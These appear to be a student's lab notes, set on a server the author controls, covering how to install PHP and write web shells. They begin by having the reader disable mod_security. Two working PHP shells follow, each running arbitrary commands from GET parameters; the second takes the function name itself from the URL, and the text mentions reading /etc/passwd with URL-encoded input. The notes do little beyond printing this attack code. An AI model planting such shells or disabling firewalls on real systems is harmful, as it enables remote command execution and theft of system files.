## Prep

Before this event make sure that mod_security is disabled so that we are able to proceed.
- Go to `/etc/httpd/conf.d` and comment out the above lines in `mod_security.conf`

- <img width="499" height="137" alt="Screenshot 2026-04-07 211837" src="https://github.com/user-attachments/assets/f2b13d4e-6987-4ac4-a2f3-8d36169e8504" />

## Installing PHP 

```
yum install php php-common php-cli php-curl php-v 
systemctl restart httpd

```
Create a basic php file and access it from the web browser (changing index.html to index.php via the `mv` command):

<img width="434" height="118" alt="image" src="https://github.com/user-attachments/assets/4b3bd9cb-5e8d-43c3-986d-b5efeeee13c7" />

- <img width="610" height="326" alt="image" src="https://github.com/user-attachments/assets/b4d7fd6e-5eb2-46c5-ba8c-00c62ce4f4a6" />

---
This form allows for commands to be answered by the server 

<img width="417" height="214" alt="image" src="https://github.com/user-attachments/assets/db668e6d-b994-4a0b-a534-e1cea5f4a6f0" />

--- 

Now this new file will allow you to execute `cat /etc/passwd` through your php file, also you cannot send spaces so %encoding must be used.

```
<?php

$command1 = $_GET["cmm"];
$output = system($command1); 
echo($output); 

?>

```

Now we are going to create a script that only uses GET in it. 

```
<?php
echo("This is Elijah Script "); 

$command1 = $_GET["cmm"];
$command2 = $_GET["system"]; 
$command2($command1); 

?>

```

<img width="433" height="261" alt="image" src="https://github.com/user-attachments/assets/e69c388b-cf50-4706-a510-98a6f06d06cb" />